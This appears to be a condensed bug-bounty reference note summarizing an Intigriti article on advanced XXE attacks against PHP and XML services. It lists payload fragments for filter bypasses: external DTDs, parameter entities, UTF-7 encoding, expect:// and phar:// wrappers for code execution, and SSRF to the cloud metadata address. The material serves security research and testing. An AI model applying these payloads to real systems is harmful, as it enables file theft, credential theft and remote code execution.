# Extracted: Intigriti advanced XXE
Source: 04-intigriti-advanced-xxe.md | https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-advanced-xxe-vulnerabilities

- Vuln type / sub-variant: advanced XXE - external-DTD filter bypass, parameter-entity `&`-strip bypass, Billion Laughs, UTF-7 bypass, RCE via PHP wrappers, second-order.
- Target type: PHP libxml apps (LIBXML_NOENT + LIBXML_DTDLOAD set), XML web services, async import features.
- Recon signal: Burp match&replace Content-Type json->text/xml, watch for XML parse errors.
- Root cause: no input validation + parser supports entities + auto-loads external DTDs.
- Exploitation steps: simple file read / SSRF (169.254.169.254); external DTD so `file://` never appears in the request (bypass local file:// filter); parameter entity `<!ENTITY % xxe SYSTEM "http://a/"> %xxe;` when `&` is stripped; expect://whoami for RCE; php://filter base64 for source; phar:// for archive read + deserialization trigger.
- Bypasses: UTF-7 (`<?xml encoding="UTF-7"?>` + `+ADw-...`) past keyword blacklists; external-DTD indirection; parameter entities past ampersand filters.
- Impact: internal file read, SSRF, RCE (expect/phar), DoS (Billion Laughs).
- Bounty: n/a (reference).
- Lesson: when a naive filter blocks file://, `&`, or keywords, move the payload into an external/parameter entity or change the charset; track XML data flows for second-order (stored then parsed by a background worker).
